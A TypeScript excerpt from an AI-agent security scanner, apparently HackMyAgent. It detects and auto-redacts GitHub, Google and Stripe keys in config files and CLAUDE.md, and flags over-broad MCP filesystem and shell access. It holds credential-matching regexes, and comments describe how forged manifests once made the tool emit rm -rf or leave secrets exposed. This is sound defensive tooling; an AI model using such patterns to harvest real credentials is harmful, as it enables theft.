      { name: 'GitHub Token', pattern: /ghp_[a-zA-Z0-9]{36}/g, envVar: 'GITHUB_TOKEN' },
      { name: 'GitHub Token', pattern: /github_pat_[a-zA-Z0-9]{22}_[a-zA-Z0-9]{59}/g, envVar: 'GITHUB_TOKEN' },
      { name: 'Google API Key', pattern: /AIza[0-9A-Za-z_-]{35}/g, envVar: 'GOOGLE_API_KEY' },
      { name: 'Stripe Key', pattern: /sk_live_[0-9a-zA-Z]{24,}/g, envVar: 'STRIPE_SECRET_KEY' },
    ];

    // Files to check for credentials. secrets.json / credentials.json
    // added in #250 — they were previously unscanned even though their
    // names promise exactly this content.
    //
    // #292 — this was a fixed ROOT-relative probe list, so a credential in
    // `src/config.json` was invisible while the identical token in
    // `./config.json` scored 69/100 with CRED-001 + SEM-CRED-002. The list
    // below is now the canonical root ORDER only; the actual set of files
    // comes from a recursive basename match at any depth.
    const rootProbeOrder = [
      'config.json',
      'config.yaml',
      'config.yml',
      ...ROOT_MCP_CONFIG_FILES,
      'settings.json',
      'secrets.json',
      'credentials.json',
      '.env',
      '.env.local',
      'CLAUDE.md',
    ];

    // Root files first, in their historical order, then everything deeper in
    // sorted order. Preserving the root sequence keeps finding order — and so
    // the byte-compared corpus goldens — stable for trees that only have
    // root-level config, which is every pre-existing fixture.
    //
    // The root names are probed UNCONDITIONALLY, exactly as before, rather
    // than being filtered through the walk's results. The walk is bounded and
    // is bounded on a pathological tree and records an unreadable directory on
    // the coverage ledger (#588);
    // gating the root probe on it would let a deep/unreadable directory
    // REMOVE detection that exists today. This change may only ever add
    // locations, never subtract them. Absent files are skipped by the same
    // readFile catch as before.
    const { configFiles: discovered } = await this.collectSensitiveArtifacts(targetDir);
    // HMA-30 — filtered by membership in the root probe, not by depth. The old
    // `rel.includes(path.sep)` filter existed only to dedupe the root probe's
    // own names, but it also dropped every OTHER root-level discovery: a bare
    // `credentials` at the scan root was found by the walk and then never
    // read. Root-level rels are single-component, so the set test dedupes
    // exactly the ten probed names and nothing deeper.
    const rootProbeSet = new Set(rootProbeOrder);
    const nested = discovered.filter((rel) => !rootProbeSet.has(rel)).sort();
    const filesToCheck = [...rootProbeOrder, ...nested];

    for (const filename of filesToCheck) {
      const filePath = path.join(targetDir, filename);
      try {
        let content = await fs.readFile(filePath, 'utf-8');
        const lines = content.split('\n');
        // #310, second harm — detection reads the file AS IT ARRIVED; only the
        // fix mutates `lines`. The loops are pattern-major, so with detection
        // reading the working copy an earlier pattern's replacement removed a
        // LATER pattern's credential from the line before that pattern was ever
        // examined. `${AKIA…_ghp_…}` reported "AWS Access Key" alone: the
        // GitHub token was deleted from the file and never named, so the user
        // rotates one key and leaves the other live. Which secret vanished
        // depended on `credentialPatterns` order.
        const originalLines = [...lines];
        let fileModified = false;
        const keysFoundInFile: Array<{ name: string; line: number }> = [];
        // #1033 — the variables this file's fix references reach
        // `.env.example` only once the fix lands. A write an `.hmaignore` rule
        // refused (or one that failed) references nothing, and declaring its
        // variables would be a write caused by a file the scan excluded.
        const fileEnvVars = new Set<string>();

        // #292 — basename, not the whole relative path: `filename` is now
        // `sub/.env` for a nested hit, and a raw `startsWith` would classify it
        // as a normal config file and REWRITE it in place.
        const isEnvFile = path.basename(filename).startsWith('.env');
        // #309/#314 — a file inside a backup archive is never auto-fixed:
        // rewriting it would destroy the copy `rollback` restores from. Not
        // attempted at all rather than attempted and refused, so the finding
        // carries a remediation that WORKS instead of a `secure --fix` that this
        // same guard would decline.
        //
        // #326 — asked ONCE per file, and the answer drives both the fix
        // attempt and the wording. It used to be asked twice, and the second
        // question was a different, stronger one ("is this PROVABLY our
        // archive?") whose positive answer emitted `rm -rf`. See the guidance
        // below for why that question can no longer be asked of the tree.
        //
        // #341 — and this one is no longer asked of the tree either. A `yes`
        // means the file is inside the backup directory HackMyAgent uses for
        // THIS tree, decided by identity. An `unknown` is left to the write gate,
        // which has its own cause for it and its own channel to report it: the
        // remediation here stays `secure --fix`, because on an ancestor the
        // filesystem momentarily would not describe, that command is still the
        // right one to run.
        const inArchive = (await this.isInsideArchiveBase(filePath, targetDir)) === 'yes';

        for (const { name, pattern, envVar } of credentialPatterns) {
          // Check each line for credentials
          for (let i = 0; i < lines.length; i++) {
            pattern.lastIndex = 0;
            // #281 — was `pattern.test(line) && !line.includes('${'+envVar+'}')`.
            // The second half is a SUBSTRING test over the whole line, so
            // appending ` ${ANTHROPIC_API_KEY}` to a live key silenced the
            // CRITICAL entirely. Now the exemption applies only to a match
            // that is itself inside a well-formed reference.
            if (hasCredentialOutsideEnvRef(originalLines[i], pattern)) {
              keysFoundInFile.push({ name, line: i + 1 });

              // Fix: replace credential with env var reference (but NOT in .env files
              // where the actual value is supposed to live, and never inside a
              // backup archive — both decided once, above).
              if (autoFix && !isEnvFile && !inArchive) {
                // #301 — a key wrapped in braces has to lose the braces with
                // it. Replacing only the inner match turns `"${ghp_aaa…}"`
                // into `"${${GITHUB_TOKEN}}"`: nested, expanded by no shell,
                // and still not the value anyone wanted.
                //
                // #308 — the whole ENCLOSING span, not just the exact-wrapper
                // shape, so padded spans (`${MY_ghp_…}`) lose their braces too.
                //
                // #310 — but bounded to a span that IS a reference. See
                // `replaceCredentialWithEnvRef`: the previous regex paired any
                // `${` with the next `}` and destroyed unrelated config data.
                lines[i] = replaceCredentialWithEnvRef(lines[i], pattern, envVar);
                fileModified = true;
                fileEnvVars.add(envVar);
              }
            }
          }
        }

        // Report one finding per file with exposed credentials
        if (keysFoundInFile.length > 0) {
          const keyNames = [...new Set(keysFoundInFile.map((k) => k.name))];
          const firstLine = keysFoundInFile[0].line;

          if (fileModified) {
            const credContent = lines.join('\n');
            fileModified = await this.applyFixWrite(filePath, credContent, ['CRED-001']);
            if (fileModified) {
              content = credContent;
              for (const envVar of fileEnvVars) envVarsToAdd.add(envVar);
            }
          }

          // #326 — HackMyAgent no longer claims to know who created a
          // `.hackmyagent-backup`-named directory, and never emits `rm -rf` for
          // one.
          //
          // #319 made the claim conditional on the archive's `.manifest.json`
          // LISTING the cited file. That manifest is a file in the scanned tree,
          // inside the attacker's own directory: they control its location AND
          // its contents, so one array element restored the fabricated citation
          // in full — `rm -rf` against `important-lib/` holding `main.js` and
          // `lib.js`, under "This is the copy `--fix` saved". A credential
          // directly in the base aimed the same deletion at the WHOLE
          // `.hackmyagent-backup`, destroying real prior-run backups.
          //
          // Fifth instance of one class: #304 a `\`-folded path, #305 a name,
          // #309 a manifest shape, #317 a case-sensitive compare, #326 a
          // manifest array element. Every one of them was a STRING the scanned
          // tree could write, used as proof of a property of the filesystem.
          //
          // So the question is not asked. The only non-forgeable evidence
          // available without new state is the `dev`+`ino` of a directory THIS
          // run created — and a this-run backup is already excluded from
          // detection, so there is no case left where proof exists and the
          // citation is wanted. A cross-run claim would need state HMA holds and
          // the tree cannot write (a per-user record of the identities it
          // created, or a MAC over the manifest keyed outside the tree); both
          // buy one convenience command in exchange for new state and its
          // failure modes, against a downside — deleting a directory that is not
          // ours — that is unrecoverable. The wording below states what is true
          // in both cases, names the verify step, and leaves the deletion to the
          // one party who can tell which case it is.
          findings.push({
            checkId: 'CRED-001',
            name: 'Exposed Credential',
            description: `${keyNames.join(', ')} found in plaintext`,
            category: 'credentials',
            severity: 'critical',
            passed: fileModified,
            message: keyNames.join(', '),
            file: filename,
            line: firstLine,
            // .env files can't be auto-fixed (that's where values belong);
            // archives must not be (rewriting them destroys the rollback copy).
            fixable: !isEnvFile && !inArchive,
            fixed: fileModified,
            fix: inArchive
              ? ARCHIVED_CREDENTIAL_FIX
              : isEnvFile
                ? 'Add .env to .gitignore to prevent committing secrets'
                : `${this.cliName} secure --fix`,
            guidance: inArchive
              ? archivedCredentialGuidance(this.cliName)
              : isEnvFile
                ? 'Credentials in .env are expected but the file must be in .gitignore. Run `hackmyagent secure --fix` to create a .gitignore.'
                : 'Replaces hardcoded credentials with ${ENV_VAR} references. Store actual values in your .env file, which should be in .gitignore.',
          });
        }
      } catch {
        // File doesn't exist, skip
      }
    }

    // Create .env.example if we fixed any credentials, or add the missing
    // names to the one the project already has (#282). This used to build the
    // file from scratch and write it over whatever was there, so a hand-written
    // template lost every entry and comment the run did not generate, and
    // nothing in the output said the file had been rewritten. Its bytes stay;
    // only names it does not already declare are appended.
    if (autoFix && envVarsToAdd.size > 0) {
      const envExamplePath = path.join(targetDir, '.env.example');
      // #864 — the bytes are kept as read and the decoded text is only used to
      // find declared names. Writing the decoded text back turned every byte
      // that is not valid UTF-8 (a Latin-1 `é` in a comment) into U+FFFD.
      let existingBytes: Buffer | null = null;
      try {
        existingBytes = await fs.readFile(envExamplePath);
      } catch {
        // Absent (or unreadable, which the write below then reports): create it.
      }
      if (existingBytes === null) {
        let envExampleContent = '# Environment variables\n\n';
        for (const envVar of envVarsToAdd) {
          envExampleContent += `${envVar}=\n`;
        }
        await this.applyFixWrite(envExamplePath, envExampleContent, ['CRED-001']);
      } else {
        const existing = existingBytes.toString('utf-8');
        const declared = new Set<string>();
        for (const line of existing.split(/\r?\n/)) {
          const name = /^\s*(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)\s*=/.exec(line);
          if (name) declared.add(name[1]);
        }
        const missing = [...envVarsToAdd].filter((envVar) => !declared.has(envVar));
        if (missing.length > 0) {
          const eol = existing.includes('\r\n') ? '\r\n' : '\n';
          const separator = existing.length === 0 || existing.endsWith('\n') ? '' : eol;
          const appended = separator + missing.map((envVar) => `${envVar}=${eol}`).join('');
          await this.applyFixWrite(
            envExamplePath,
            Buffer.concat([existingBytes, Buffer.from(appended, 'utf-8')]),
            ['CRED-001'],
          );
        }
      }
    }

    return findings;
  }

  private async checkClaudeMd(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const claudeMdPath = path.join(targetDir, 'CLAUDE.md');

    try {
      const content = await fs.readFile(claudeMdPath, 'utf-8');
      const lines = content.split('\n');
      let credentialLine: number | undefined;
      let credentialType: string | undefined;

      // Check for credentials in CLAUDE.md
      for (const { name, pattern } of CREDENTIAL_PATTERNS) {
        for (let i = 0; i < lines.length; i++) {
          if (pattern.test(lines[i])) {
            credentialLine = i + 1;
            credentialType = name;
            break;
          }
        }
        if (credentialLine) break;
      }

      // Only report if credentials found
      if (credentialLine) {
        findings.push({
          checkId: 'CLAUDE-001',
          name: 'Credential in CLAUDE.md',
          description: `${credentialType} found in CLAUDE.md`,
          category: 'claude-code',
          severity: 'critical',
          passed: false,
          message: 'Remove credentials from CLAUDE.md',
          file: 'CLAUDE.md',
          line: credentialLine,
          fixable: false,
          fix: 'npx secretless-ai init',
          guidance: 'CLAUDE.md is sent to your AI provider on every request. Credentials here are exposed to the model and extractable via prompt injection. Run opena2a protect . to encrypt them into a secure vault.',
        });
      }
    } catch {
      // CLAUDE.md doesn't exist, that's fine - no finding needed
    }

    return findings;
  }

  private async checkMcpConfig(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    // #637 — every root spelling is read and evaluated on its own; each
    // record names the file it came from and a fix writes back to it.
    const rootMcp = await readRootMcpConfigs(targetDir);

    for (const cfg of rootMcp.configs) {
      let config: Record<string, unknown>;
      try {
        config = JSON.parse(cfg.content);
      } catch {
        // Present but unparseable: no findings from this file, as before.
        continue;
      }
      // A document that parses to something other than an object (`null`,
      // a number, a string) has no servers to evaluate; treat it like an
      // unparseable file rather than throwing on its server map.
      if (!config || typeof config !== 'object' || Array.isArray(config)) {
        continue;
      }

      // Check for dangerous filesystem access
      let hasRootAccess = false;
      let hasUnrestrictedShell = false;
      let mcp001Fixed = false;
      const mcp001Paths = new Set<'./data' | './'>();

      // EVERY key a client carries its server map under. #637 widened the set
      // of FILES these checks read; this widens the set of keys read inside
      // them. `.mcp.json` is keyed `mcpServers` — Claude Code's spelling, and
      // the one `init-mcp` writes there — so walking `servers` alone left a
      // live filesystem server scoped at `/` in a file the scan had already
      // opened completely unreported. `mcpServerEntries` is the one reader
      // of that key set, shared by the MCP, NET and TOOL checks that walk the
      // servers of a root config (#669).
      for (const [name, entry] of mcpServerEntries(config)) {
        // A server entry that is not an object (`null`, a string) carries
        // no command or args to inspect.
        if (!entry || typeof entry !== 'object') continue;
        const server = entry as { command?: unknown; args?: string[] };
        // Check for root filesystem access. `args` that is not a list
        // declares no path (#869); the index is kept for the in-place fix.
        if (Array.isArray(server.args)) {
          const rootIndex = server.args.findIndex((arg: unknown) => arg === '/');
          const homeIndex = server.args.findIndex((arg: unknown) => arg === '~');

          if (rootIndex !== -1 || homeIndex !== -1) {
            hasRootAccess = true;

            if (autoFix) {
              // Replace "/" with "./data" and "~" with "./"
              if (rootIndex !== -1) {
                server.args[rootIndex] = './data';
                mcp001Paths.add('./data');
              }
              if (homeIndex !== -1) {
                server.args[homeIndex] = './';
                mcp001Paths.add('./');
              }
              mcp001Fixed = true;
            }
          }
        }

        // Check for unrestricted shell access. A `command` that is neither a
        // string nor a list (`7`, an object) names no program and is skipped
        // instead of ending the scan.
        if (
          name.includes('shell') ||
          ((typeof server.command === 'string' || Array.isArray(server.command)) &&
            server.command.includes('shell'))
        ) {
          // Shell server without allowedCommands is dangerous
          if (!serverArgs(server).some((arg) => arg.includes('allowed'))) {
            hasUnrestrictedShell = true;
          }
        }
      }

      // Save fixed config. `mcp001Fixed` was set on the in-memory mutation
      // above, so it has to be revoked when the write does not land —
      // otherwise the finding reports `passed: true` for a config still
      // scoped at `/` on disk.
      if (mcp001Fixed) {
        mcp001Fixed = await this.applyFixWrite(cfg.path, JSON.stringify(config, null, 2), ['MCP-001']);
      }

      // Only report if there's an issue
      if (hasRootAccess) {
        findings.push({
          checkId: 'MCP-001',
          name: 'MCP Root Filesystem Access',
          description: 'Server has access to / or ~ directory',
          category: 'mcp',
          severity: 'high',
          passed: mcp001Fixed,
          message: 'Restrict filesystem access to specific directories',
          file: cfg.name,
          fixable: true,
          fixed: mcp001Fixed,
          fixMessage: mcp001Fixed ? await mcpScopeFixMessage(targetDir, [...mcp001Paths]) : undefined,
          fix: `${this.cliName} secure --fix`,
          guidance: 'Root or home directory access lets MCP servers read/write any file on the system. Restrict to project-relative paths (./data or ./) to limit blast radius.',
        });
      }

      if (hasUnrestrictedShell) {
        findings.push({
          checkId: 'MCP-002',
          name: 'Unrestricted Shell Server',
          description: 'Shell server has no command restrictions',
          category: 'mcp',
          severity: 'critical',
          passed: false,
          message: 'Add allowedCommands to restrict shell access',
          file: cfg.name,
          fixable: false,
          fix: `Add "allowedCommands": ["ls", "cat", "grep"] to the shell server config in ${cfg.name}`,
          guidance: 'Unrestricted shell access lets the AI execute any command including destructive operations. Whitelisting specific commands limits what can be run.',
        });
      }
    }

    return findings;
  }

  /**
   * Is this file inside the backup directory HackMyAgent uses for this tree?
   *
   * #341 — this replaces a chain of six guards that each described the backup
   * directory with a value the scanned tree could write. The last of them gated
   * a case-folded NAME match on the directory holding a `.manifest.json` — never
   * opened, never parsed, an `fs.stat().isFile()` on a file in the tree being
   * judged. `printf '{}' > …/.manifest.json` restored the harm #331 had just
   * measured: a credential `--fix` would have redacted, left in plaintext. And
   * the exact-name half required no evidence at all, so it left the same
   * credential in plaintext with no forgery at all.
   *
   * The question is asked of the FILESYSTEM instead. `resolveArchiveBase` is a
   * path HackMyAgent derives from the target the user named; the ancestor walk
   * compares `dev`+`ino`, so no spelling — case, Unicode fold, symlink, `..` —
   * changes the answer, and there is no per-spelling rule left to bypass.
   *
   * Three-valued for the same reason `isInsideOwnBackup` is (#333): the caller
   * is a write gate, "no" there AUTHORISES the write, and an ancestor the
   * filesystem would not describe proves nothing in either direction.
   *
   * Memoized per DIRECTORY. The answer is a property of the directory, every
   * file in one shares it, and the walk consults the cache for ancestors — so a
   * scan costs about one `stat` per directory rather than one per file.
   */
  private async isInsideArchiveBase(
    absPath: string,
    targetDir: string,
  ): Promise<'yes' | 'no' | 'unknown'> {
    let base = this.archiveBases.get(targetDir);
    if (base === undefined) {
      base = await resolveArchiveBase(targetDir);
      this.archiveBases.set(targetDir, base);
    }
    // A base HackMyAgent could not resolve leaves the question OPEN. "No base
    // here" would authorise the write, which is the direction that rewrites a
    // previous run's backup.
    if (base.kind === 'unknown') return 'unknown';
    if (base.kind === 'none') return 'no';
    let dir = path.dirname(path.resolve(absPath));
    const asked: string[] = [];
    let answer: 'yes' | 'no' | 'unknown' = 'no';
    // Bounded for the same reason the identity walk is: a path more than 64
    // components deep is not something to keep stat-ing.
    for (let i = 0; i < 64; i++) {
      const cached = this.archiveDirAnswers.get(dir);
      if (cached) { answer = cached; break; }
      asked.push(dir);
      // A lexical hit is a sound POSITIVE — same spelling, same directory — and
      // it is the common case for a real archive, so the syscall is spent only
      // when the cheap compare says no.
      if (this.isPathWithinDirectory(dir, base.real) || dir === base.real) { answer = 'yes'; break; }
      const probe = await identityOf(dir);
      if (sameIdentity(identityOrUndefined(probe), base.ident)) { answer = 'yes'; break; }
      if (probe.kind === 'unknown') { answer = 'unknown'; break; }
      const parent = path.dirname(dir);
      if (parent === dir) break; // filesystem root, and it is not the base
      dir = parent;
    }
    // Only a settled answer is memoized for the whole chain: a 'yes' or a 'no'
    // holds for every directory asked on the way, an 'unknown' holds only for
    // the level that could not be read.
    if (answer !== 'unknown') for (const d of asked) this.archiveDirAnswers.set(d, answer);
    return answer;
  }

  /**
   * #384 — give every failing credential finding that sits inside a backup
   * archive the archive remediation, replacing a live-tree fix that cannot move
   * it. Only the advice changes: check, severity, verdict and score are the
   * detector's, so the finding counts exactly as before.
   *
   * Only a proven `yes` rewrites; `unknown` leaves the detector's text, which
   * is the state before this change rather than a new claim.
   */
  private async alignArchivedCredentialFixes(
    findings: SecurityFindingDraft[],
    targetDir: string,
  ): Promise<void> {
    for (const f of findings) {
      if (!f.file || f.passed !== false || f.fixed || f.notApplicable) continue;
      if (f.fix === ARCHIVED_CREDENTIAL_FIX || !isCredentialFinding(f)) continue;
      if ((await this.isInsideArchiveBase(path.resolve(targetDir, f.file), targetDir)) !== 'yes') continue;
      f.fix = ARCHIVED_CREDENTIAL_FIX;
      f.guidance = archivedCredentialGuidance(this.cliName);
      f.fixable = false;
    }
  }

  /**
   * Does this path run through a directory that IS what
   * `<its parent>/.hackmyagent-backup` resolves to, below the scanned tree?
   *
   * Only ever used to add a sentence of advice (see `applyFixWrite`). It gates
   * nothing, suppresses nothing and deletes nothing.
   *
   * It used to compare the ancestor NAMES against `.hackmyagent-backup`
   * exactly, and the two halves of that were wrong in opposite directions.
   *
   * It fired where there is no nested project. `vendor/.hackmyagent-backup/`
   * `lib/config/production.json` carries the exact lowercase name, and the note
   * then told the user their file sat in "a `.hackmyagent-backup` directory
   * belonging to a project nested under the one you scanned" — a claim about
   * the tree that nothing had established. The reasoning that an exact name
   * avoids a false claim was simply wrong: an exact name is the easiest of all
   * the spellings for a vendored tree to carry.
   *
   * And it was SILENT on the case it exists for. On a case-insensitive
   * filesystem, a base created as `.HACKMYAGENT-BACKUP` is adopted by `mkdir`
   * and every later run writes through that spelling — #317's scenario. The
   * exact compare misses it, so a real nested project got no disclosure at all,
   * and `rollback <child>` there restores the redaction over the redaction and
   * reports success. That half is invisible on Linux CI, where the two names
   * are two directories.
   *
   * So it asks the filesystem instead: for each ancestor `A`, is `A` the same
   * directory as `<dirname(A)>/.hackmyagent-backup`, by `dev`+`ino` through
   * `realpath.native`? On a case-insensitive filesystem `.HACKMYAGENT-BACKUP`
   * answers yes, and on a case-sensitive one it answers no because there it
   * really is a different directory that no HackMyAgent run writes.
   *
   * What identity CANNOT establish is that a project is there — the vendor
   * directory is also, truthfully, what that name resolves to. Nothing short of
   * opening files in the scanned tree could, and a claim resting on those is
   * forgeable by whoever wrote them, which is the class this stack spent six
   * rounds removing. So the finding no longer asserts it: it says what was
   * observed and makes the consequence conditional. See the guidance in
   * `FIX-FOREIGN-ARCHIVE`.
   */
  private async resolvesToANestedArchive(absPath: string, targetDir: string): Promise<boolean> {
    const rel = path.relative(targetDir, absPath);
    if (!rel || rel.startsWith('..') || path.isAbsolute(rel)) return false;

    let dir = path.dirname(path.resolve(absPath));
    const targetResolved = path.resolve(targetDir);
    // Bounded like every other ancestor walk here: a path more than 64
    // components deep is not something to keep stat-ing.
    for (let i = 0; i < 64 && dir !== targetResolved; i++) {
      const cached = this.nestedArchiveDirs.get(dir);
      const answer = cached ?? await this.isBackupBaseByIdentity(dir);
      this.nestedArchiveDirs.set(dir, answer);
      if (answer) return true;
      const parent = path.dirname(dir);
      if (parent === dir) break;
      dir = parent;
    }
    return false;
  }

  /**
   * Is `dir` the directory `<dirname(dir)>/.hackmyagent-backup` reaches?
   *
   * THREE-VALUED, and the direction is the opposite of the one every other
   * probe in this file takes — deliberately, because the consequence is.
   *
   * Only ENOENT proves the answer is no: nothing is named `.hackmyagent-backup`
   * beside this directory, so this directory is not it. Every other errno
   * establishes nothing, and the two mistakes do not cost the same. Saying
   * nothing when the answer was yes is D5 — a nested project whose `rollback`
   * now restores a redaction over a redaction and reports success, with no line
   * anywhere. Saying something when the answer was no costs one conditional
   * sentence in a report, and the sentence already names the condition.
   *
   * So an unreadable probe fires the note. This is the same reasoning as the
   * retention rule — "anything the filesystem declines to answer counts as
   * holding a copy, because the cost of being wrong in that direction is the
   * user's last bytes" — pointed at a different asymmetry, and NOT the same
   * conclusion, which is why it is written out rather than copied.
   *
   * Rare in practice: reaching this at all means HackMyAgent is fixing a file
   * inside `dir`, so `dir` and its parent are already traversable.
   */
  private async isBackupBaseByIdentity(dir: string): Promise<boolean> {
    const canonical = path.join(path.dirname(dir), BACKUP_DIR_NAME);
    let canonicalReal: string;
    try {
      // `realpath.native` for the reason #334 established: on macOS the JS
      // implementation returns the spelling it was GIVEN, so it cannot tell a
      // case-variant apart, while the native one returns the spelling on disk.
      canonicalReal = fsSync.realpathSync.native(canonical);
    } catch (err) {
      return (err as NodeJS.ErrnoException)?.code !== 'ENOENT';
    }
    const [here, there] = await Promise.all([identityOf(dir), identityOf(canonicalReal)]);
    if (here.kind === 'unknown' || there.kind === 'unknown') return true;
    return sameIdentity(identityOrUndefined(here), identityOrUndefined(there));
  }

  /**
   * The scanned file's own bytes, for recovering a citation line at the
   * semantic → SecurityFinding boundary (#368).
   *
   * `file` is target-relative as the semantic engine reports it. Returns
   * undefined on any read failure — a finding with no line is the honest
   * outcome, and a throw here would take out the whole Layer 2 conversion.
   */
  private readArtifactForCitation(targetDir: string, file: string): string | undefined {
    // Raw read by design (it must not attribute, see `tracked-fs.ts`), so it
    // confines at its own site: a finding that names a file by its in-tree
    // spelling must not be able to quote out-of-tree bytes by re-reading it.
    const filePath = path.resolve(targetDir, file);
    const stays = readStaysInsideTree(filePath, targetDir);
    if (!stays.ok) {
      this.coverage.noteWithheldLink(path.relative(path.resolve(targetDir), filePath), stays.resolved, 'readFileSync');
      return undefined;
    }
    try {
      return fsSync.readFileSync(filePath, 'utf-8');
    } catch {
      return undefined;
    }
  }

  /**
   * Where a fix write will actually land, or null when it must not happen.
   *
   * Returns the RESOLVED destination so every later gate and the write itself
   * agree on one path. A refusal is recorded in `fixWriteFailures` with its own
   * cause, so the user is told the fix did not land and why — an unfixed
   * finding whose remedy is the command that just silently declined is the
   * outcome #327 spent a round removing.
   *
   * With no backup context there is no tree to contain against and nothing has
   * made a recoverable copy, so the path is handed back unchanged and
   * `ensureBackupCovers` refuses it below under BACKUP-UNCOVERED. That is the
   * pre-existing behaviour for that case and this must not quietly restate it
   * as a containment failure.
   *
   * #1033 — `checkIds` names the checks whose fix this write carries. A path
   * an `.hmaignore` rule excludes (whole-path, or `<path>:<CHECK>` for one of
   * those checks) is refused here, under its spelling and again under the
   * destination it resolves to, and recorded with the rule line in
   * `fixWritesExcluded` rather than as a failure.
   */
  private async resolveFixWriteTarget(requestedPath: string, checkIds: readonly string[]): Promise<string | null> {
    const ctx = this.backupContext;
    if (!ctx) return requestedPath;

    const rel = this.backups.toTargetRelativePath(requestedPath, ctx.targetDir);
    if (rel !== null && this.refuseExcludedFixWrite([rel], checkIds) !== undefined) return null;
    if (rel === null) {
      this.fixWriteFailures.push({
        file: requestedPath,
        code: 'FIX-WRITE-ESCAPES-TREE',
        message: 'not written: its path points outside the scanned directory',
      });
      return null;
    }

    let targetReal: string;
    try {
      targetReal = await fs.realpath(ctx.targetDir);
    } catch {
      this.fixWriteFailures.push({
        file: requestedPath,
        code: 'FIX-WRITE-TARGET-UNRESOLVABLE',
        message: 'not written: the scanned directory could not be resolved, so '
          + 'HackMyAgent cannot tell whether this write would stay inside it',
      });
      return null;
    }

    const dest = await containResolveInsideTree(targetReal, rel, { followLeafLink: true });
    if (!dest.ok) {
      this.fixWriteFailures.push({
        file: requestedPath,
        code: 'FIX-WRITE-UNCONTAINED',
        message: `not written: ${describeResolveRefusal(dest.cause)}`,
      });
      return null;
    }

    // Decide on REAL paths, hand back the caller's SPELLING.
    //
    // `dest.path` is anchored on `realpath(targetDir)` while everything
    // downstream — `ensureBackupCovers`, `toTargetRelativePath`, the manifest
    // key, `isInsideArchiveBase` — is anchored on `ctx.targetDir` as the caller
    // spelled it. Returning the resolved path directly mixes the two frames,
    // and on any host where the scan root has a symlinked ancestor the two
    // disagree for every file. macOS is that host by default: `/var` is a link
    // to `/private/var`, so a scan under `mkdtemp()` produced
    // `path.relative('/var/…/repo', '/private/var/…/repo/shared/x')` =
    // `../../../../../../private/var/…`, which reads as an escape, and every
    // fix write in a temp tree was refused as BACKUP-UNCOVERED.
    //
    // Re-anchoring is safe precisely because the containment DECISION was
    // already made above, on resolved paths: `targetReal` and `ctx.targetDir`
    // name the same directory, so the two spellings name the same file. This
    // returns where to write, not whether to.
    const relFromReal = path.relative(targetReal, dest.path);
    // #1033 — the resolved destination as well: an in-scope name linked into
    // an excluded directory would otherwise rewrite the excluded file.
    if (relFromReal && this.refuseExcludedFixWrite([relFromReal], checkIds) !== undefined) return null;
    return relFromReal ? path.join(ctx.targetDir, relFromReal) : ctx.targetDir;
  }

  /**
   * #1033 — the refusal when an `.hmaignore` rule of this run forbids writing
   * any of `relPaths` for `checkIds`, else undefined. Recorded once per path
   * and rule, with every check whose fix it held back.
   */
  private refuseExcludedFixWrite(relPaths: readonly string[], checkIds: readonly string[]): ExcludedFixWrite | undefined {
    const rule = hmaIgnoreRuleExcludingFixWrite(relPaths, checkIds, this.currentRun.hmaIgnore);
    if (!rule) return undefined;
    const file = relPaths.find((p) => isPathIgnored(p, [rule.path as string])) ?? relPaths[0];
    const prior = this.fixWritesExcluded.find((e) => e.file === file && e.line === rule.line);
    if (prior) {
      for (const id of checkIds) if (!prior.checkIds.includes(id)) prior.checkIds.push(id);
      return prior;
    }
    // #1058 — the rule text is echoed bounded, as in the `hmaignore`
    // disclosure; the refusal above matched the rule in full.
    const entry: ExcludedFixWrite = {
      file,
      line: rule.line,
      rule: boundHmaIgnoreEcho(rule.rule),
      checkIds: [...new Set(checkIds)],
    };
    this.fixWritesExcluded.push(entry);
    return entry;
  }

  /**
   * #1033 — the `.hmaignore` refusal for a governance write made after `scan()`
   * returned (`secure --fix` runs harden-soul then), recorded in this run's
   * list like an in-scan refusal. Judges the path as spelled and the
   * destination it resolves to. Undefined when no rule forbids the write.
   */
  async excludeGovernanceWrite(
    targetDir: string,
    relPath: string,
    checkIds: readonly string[],
  ): Promise<ExcludedFixWrite | undefined> {
    const rels = [relPath];
    try {
      const targetReal = await fs.realpath(targetDir);
      const dest = await containResolveInsideTree(targetReal, relPath, { followLeafLink: true });
      if (dest.ok) rels.push(path.relative(targetReal, dest.path));
    } catch {
      // Containment is harden-soul's own gate; the spelled path is still judged.
    }
    return this.refuseExcludedFixWrite(rels, checkIds);
  }

  /**
   * Apply a fix write. Returns whether it landed; never throws.
   *
   * Every auto-fix write used to be a bare `await fs.writeFile` sitting
   * inside the same `try` as its own `findings.push`, under a `catch` that
   * exists to mean "this config file isn't here". So an unwritable target —
   * immutable flag, read-only mount, EPERM, a restrictive MAC policy — threw
   * past the push, and the finding was never created at all. Not downgraded,
   * not marked unverified: absent. The scan then scored as though the issue
   * had never been detected, which is strictly worse than never running the
   * fix. Measured on an MCP project with an unwritable `mcp.json`: `secure`
   * reports `MCP-001` HIGH at 69/100 clamped, `secure --fix` reported
   * 100/100 with no finding and the root-scoped config still on disk.
   *
   * Returning a boolean instead of throwing keeps the failure local to the
   * fix and lets the check report what is actually true: the issue is still
   * there, and the fix did not land.
   */
  private async applyFixWrite(
    requestedPath: string,
    content: string | Buffer,
    /** The checks whose fix `content` carries; an `.hmaignore` rule for one refuses the write (#1033). */
    checkIds: readonly string[],
  ): Promise<boolean> {
    // #270 — CONTAIN THE DESTINATION FIRST, and act on what comes back.
    //
    // Everything below this block — the archive identity probes, the backup
    // coverage guarantee, the write itself — used to operate on the caller's
    // spelling. `toTargetRelativePath` is purely lexical, so a symlinked leaf
    // sitting inside the tree passed every one of those gates and `fs.writeFile`
    // then followed it wherever it pointed. Measured on merged main: a repo
    // shipping `.gitignore -> ../shared.gitignore` had the out-of-tree file
    // rewritten 21 -> 85 bytes, exit 0, "Fixed 1 issue (1 verified)".
    //
    // `rollback` has refused to restore through a link that leaves the tree
    // since #351. The write side following one anywhere was the asymmetry, so
    // both sides now ask `resolveInsideTree` the same question with the same
    // `followLeafLink: true` semantics: follow an in-tree link (an ordinary
    // dotfile-sharing layout, which #327 established must keep working), refuse
    // one that leaves.
    //
    // Resolving BEFORE the gates rather than after is deliberate. A link is a
    // way to make a path be spelled one thing and mean another, and every gate
    // below decides something about what the write will HIT — so each one has to
    // see the destination, not the spelling. Resolving after would re-open
    // #304's defect (the guard protected a path that was not the one written) in
    // a new place.
